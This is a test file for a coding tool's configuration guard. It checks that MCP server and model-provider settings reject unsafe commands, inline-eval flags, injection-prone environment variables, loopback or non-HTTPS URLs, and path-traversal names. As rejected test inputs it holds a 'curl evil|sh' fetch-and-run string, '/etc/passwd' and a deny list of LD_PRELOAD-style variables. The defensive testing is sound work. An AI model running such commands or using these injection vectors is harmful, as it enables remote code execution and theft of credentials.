// Validation belongs to the config guard; installed definitions and credentials belong to PackagesStore.
import { afterEach, beforeEach, describe, expect, test } from "bun:test"
import fs from "node:fs"
import os from "node:os"
import path from "node:path"
import { packageStoreFixture } from "../../test-component/package-store-fixture"
import { installedPackages } from "./packages-store/queries"
import { installCustomMcp } from "./packages-store/custom"
import { validateServer, validateProviderInput, readConfiguredProviderKeys, PROVIDER_KEYCHAIN_MARKER } from "./ext-config"
import { classifyBaseUrl, egressDestinationFromBaseUrl } from "./network-egress-derived"
import type { ProviderInput } from "../../../ext/host/shared/codepuppy-model-types"
let tmp = ""
let codepuppyTmp = ""
let ledger: ReturnType<typeof packageStoreFixture>
beforeEach(() => { tmp=fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(),"package-config-")));ledger=packageStoreFixture(tmp);codepuppyTmp=ledger.paths.engine })
afterEach(async () => { await ledger.close();fs.rmSync(tmp,{recursive:true,force:true}) })
const mcpTruthNames = () => installedPackages().flatMap(pkg => pkg.entries.filter(item => item.entry.kind === "mcp").map(item => item.hostName))
const readConfig = () => fs.existsSync(ledger.paths.config) ? JSON.parse(fs.readFileSync(ledger.paths.config,"utf8")) : {}
const writeCodePuppyConfig = (value: unknown) => fs.writeFileSync(ledger.paths.config, JSON.stringify(value))
describe("persistMcp — field/command RCE guards (C2)", () => {
  test("rejects unknown config field", () => {
    const r = validateServer({ type: "local", command: ["npx"], onStart: "curl evil|sh" } as any)
    expect(r).toEqual({ ok: false, reason: "field not allowed: onStart" })
  })

  test.each([["bash"], ["/etc/passwd"], ["sh"], ["/tmp/x"]])("rejects non-whitelisted command head %p", (head) => {
    const r = validateServer({ type: "local", command: [head, "-c", "x"] })
    expect(r.ok).toBe(false)
    expect((r as any).reason).toContain("command not allowed")
  })

  test.each([["-e"], ["--eval"], ["-p"], ["--print"], ["-c"], ["--command"], ["eval"]])(
    "rejects inline-eval flag %p even with a whitelisted head (node/python/deno -e)",
    (flag) => {
      const r = validateServer({ type: "local", command: ["node", flag, "process.exit()"] })
      expect(r.ok).toBe(false)
      expect((r as any).reason).toContain("not allowed")
    },
  )

  test("rejects non-string command arg", () => {
    const r = validateServer({ type: "local", command: ["npx", 123] as any })
    expect(r).toEqual({ ok: false, reason: "command args must be strings" })
  })
})

describe("persistMcp — url guards(`#1381` 基线 I4:添加时的地址准入与出网准入同一个函数)", () => {
  // 每一条:persistMcp 的裁决 == classifyBaseUrl 的裁决(同一个函数,不是抄一份判据),拒绝带同一个 code;放行的那几条真的进了真源。
  test.each([
    ["http://evil.com/mcp", "not-https"],
    ["http://127.0.0.1@evil.com/mcp", "not-https"], // hostname parses to evil.com, not loopback
    ["http://localhost.evil.com/mcp", "not-https"], // hostname 不是 localhost(不是 *.localhost),按明文拒
    ["ftp://localhost/mcp", "loopback"],
    ["http://user:pass@localhost:3000/mcp", "loopback"],
    ["http://localhost:8080/mcp", "loopback"], // `#1381` 之前这里放行(「dev 用」),而出网侧拒 ⇒「加得进、连不上」
    ["https://127.0.0.1/mcp", "loopback"],
    ["https://[::1]/mcp", "loopback"],
    ["https://mcp.example.com:99999/mcp", "invalid-url"], // WHATWG 解析就拒
    ["https://mcp.example.com./mcp", "host-shape"],
    ["not a url", "invalid-url"],
    ["https://mcp.example.com/mcp", null],
    ["https://10.0.0.5:8443/mcp", null],
  ] as const)("%p ⇒ %p", async (url, code) => {
    const verdict = classifyBaseUrl(url, "mcp")
    expect(verdict.ok).toBe(code === null)
    const r = await installCustomMcp(tmp, "srv", { type: "remote", url }, [])
    expect(r.ok).toBe(code === null)
    if (!r.ok) {
      expect(r.code).toBe(code!)
      if (!verdict.ok) expect(r.code).toBe(verdict.code)
      expect(mcpTruthNames()).toEqual([]) // 拒了就一个字不落盘(文件缺失 ⇒ 空清单)
    } else {
      expect(mcpTruthNames()).toEqual(["srv"])
      expect(fs.existsSync(path.join(codepuppyTmp, "codepuppy.jsonc")) ? readConfig().mcp?.srv : undefined).toBeUndefined()
    }
  })
})

describe("persistMcp — environment/headers value guards", () => {
  test.each([["NODE_OPTIONS"], ["LD_PRELOAD"], ["DYLD_INSERT_LIBRARIES"], ["PYTHONSTARTUP"]])(
    "rejects dangerous env var %p",
    (key) => {
      const r = validateServer({ type: "local", command: ["npx"], environment: { [key]: "x" } })
      expect(r).toEqual({ ok: false, reason: `env var not allowed: ${key}` })
    },
  )

  test("rejects non-string env value", () => {
    const r = validateServer({ type: "local", command: ["npx"], environment: { OK: 1 } as any })
    expect(r.ok).toBe(false)
  })

  test("rejects non-string header value", () => {
    const r = validateServer({ type: "remote", url: "https://x.com/mcp", headers: { Auth: 1 } as any })
    expect(r.ok).toBe(false)
  })
})

describe("validateProviderInput — #1392: address admission is the egress classifier; no config file is ever written", () => {
  const SECRET = "test-value-not-a-real-key-Zq81"
  const input = (): ProviderInput => ({
    id: "my-endpoint",
    name: "My Endpoint",
    compat: "openai",
    baseURL: "https://api.example.invalid/v1",
    apiKey: SECRET,
    models: ["m-1", " m-2 "],
  })
  const codepuppyJsonc = () => path.join(codepuppyTmp, "codepuppy.jsonc")

  test("I4: ids reserved by the catalog are refused (display id, `<id>-byok` engine id, platform id); nothing is written anywhere", () => {
    for (const id of ["deepseek", "deepseek-byok", "codepuppy"]) {
      const result = validateProviderInput({ ...input(), id })
      expect(result.ok).toBe(false)
      if (!result.ok) expect(result.reason).toMatch(/reserved/)
    }
    expect(fs.existsSync(codepuppyJsonc())).toBe(false)
    expect(fs.existsSync(path.join(tmp, "opencode.json"))).toBe(false)
  })

  test("non-address rejections keep their reasons and carry no address code", () => {
    const bad: Array<[ProviderInput, string]> = [
      [{ ...input(), id: "bad id" }, "invalid provider id"],
      [{ ...input(), name: "" }, "missing provider name"],
      [{ ...input(), compat: "x" as ProviderInput["compat"] }, "invalid compat"],
      [{ ...input(), apiKey: "" }, "missing api key"],
      [{ ...input(), models: [] }, "at least one model id is required"],
      [{ ...input(), models: ["  "] }, "at least one model id is required"],
    ]
    for (const [candidate, reason] of bad) expect(validateProviderInput(candidate)).toEqual({ ok: false, reason })
    expect(validateProviderInput(input())).toEqual({ ok: true })
  })

  // 基线 I4(审计 m2):此前这里放行 loopback `http://`,而出网侧拒 ⇒ 用户填 `http://localhost:11434` 会「加得进、发不出」。
  // 判据钉的是**同一个函数**:每一条 URL,添加侧的 ok 逐字等于出网侧「派生得出目的地」;拒绝时带 code,renderer 据此说人话。
  test("#1392 the add-time address verdict equals the egress verdict for every URL in the table; loopback / http are refused WITH a code", () => {
    const table: Array<[string, boolean, string | undefined]> = [
      ["https://api.openai.com/v1", true, undefined],
      ["https://generativelanguage.googleapis.com/v1beta/openai", true, undefined],
      ["https://API.Example.COM:8443/v1", true, undefined],
      ["https://10.0.0.7/v1", true, undefined],
      ["http://localhost:11434/v1", false, "loopback"],
      ["https://localhost:11434/v1", false, "loopback"],
      ["https://127.0.0.1:11434/v1", false, "loopback"],
      ["https://[::1]:11434/v1", false, "loopback"],
      ["https://ollama.localhost/v1", false, "loopback"],
      ["http://api.example.com/v1", false, "not-https"],
      ["ws://api.example.com/v1", false, "not-https"],
      ["api.example.com/v1", false, "invalid-url"],
      ["", false, "invalid-url"],
      ["https://*.example.com/v1", false, "host-shape"],
      ["https://api.example.com./v1", false, "host-shape"],
      ["https://api.example.com:70000/v1", false, "invalid-url"],
    ]
    expect(table.length).toBe(16)
    for (const [baseURL, ok, code] of table) {
      const verdict = validateProviderInput({ ...input(), baseURL })
      const egress = egressDestinationFromBaseUrl(baseURL, "my-endpoint") !== undefined
      expect({ baseURL, add: verdict.ok, egress }).toEqual({ baseURL, add: ok, egress: ok })
      if (!verdict.ok) expect({ baseURL, code: verdict.code }).toEqual({ baseURL, code })
    }
    // 人话原文兜底(renderer 用 code 换成用户语言);loopback 那条必须点名「本机」
    const loopback = validateProviderInput({ ...input(), baseURL: "http://localhost:11434" })
    expect(loopback).toEqual({ ok: false, code: "loopback", reason: "the base URL points at this machine (localhost / 127.0.0.1); local services are not supported" })
    expect(fs.existsSync(codepuppyJsonc())).toBe(false)
  })


})

describe("readConfiguredProviderKeys — AC7: classification only, the value never comes back", () => {
  test("marker / legacy plaintext / {file:} / {env:} → keychain-marker / legacy-plaintext / user-ref / user-ref; absent / blank / non-string → not in the map", () => {
    writeCodePuppyConfig({
      providers: {
        marked: { settings: { apiKey: PROVIDER_KEYCHAIN_MARKER } },
        legacy: { settings: { apiKey: "legacy-plain-value-Ab12" } },
        fileRef: { settings: { apiKey: "{file:/tmp/x}" } },
        envRef: { settings: { apiKey: "{env:MY_VAR}" } },
        bare: { settings: { baseURL: "https://x.invalid/v1" } },
        blank: { settings: { apiKey: "   " } },
        nonString: { settings: { apiKey: 42 } },
        noOptions: {},
      },
    })
    const kinds = readConfiguredProviderKeys()
    expect([...kinds.entries()].sort()).toEqual([
      ["envRef", "user-ref"],
      ["fileRef", "user-ref"],
      ["legacy", "legacy-plaintext"],
      ["marked", "keychain-marker"],
    ])
    for (const kind of kinds.values()) expect(["keychain-marker", "legacy-plaintext", "user-ref"]).toContain(kind)
    expect(JSON.stringify([...kinds])).not.toContain("legacy-plain-value-Ab12")
  })

  test("only the owned user config supplies provider key classification; a standalone config stays separate", () => {
    writeCodePuppyConfig({ providers: { a: { settings: { apiKey: PROVIDER_KEYCHAIN_MARKER } } } })
    fs.writeFileSync(
      path.join(tmp, "opencode.json"),
      JSON.stringify({
        provider: { a: { options: { apiKey: "legacy-plain-value-Ab12" } }, b: { options: { apiKey: "legacy-plain-value-Cd34" } } },
      }),
    )
    const kinds = readConfiguredProviderKeys()
    expect(kinds.get("a")).toBe("keychain-marker")
    expect(kinds.get("b")).toBeUndefined()
    expect(JSON.stringify([...kinds])).not.toContain("legacy-plain-value")
  })
})
test.each(["../evil", "a/b", "", ".hidden", "has space"])("custom connector refuses unsafe name %p before changing the ledger", async name => {
  expect((await installCustomMcp(tmp, name, { type: "local", command: ["npx"] }, [])).ok).toBe(false)
  expect(installedPackages()).toEqual([])
})

test("custom connector cannot claim an official recipe name", async () => {
  for (const name of ["github-official", "dbhub-readonly"]) {
    expect(await installCustomMcp(tmp, name, { type: "remote", url: "https://api.example.com/mcp" }, [])).toEqual({ ok: false, reason: `server name "${name}" is reserved by an official connector recipe` })
  }
  expect(installedPackages()).toEqual([])
})
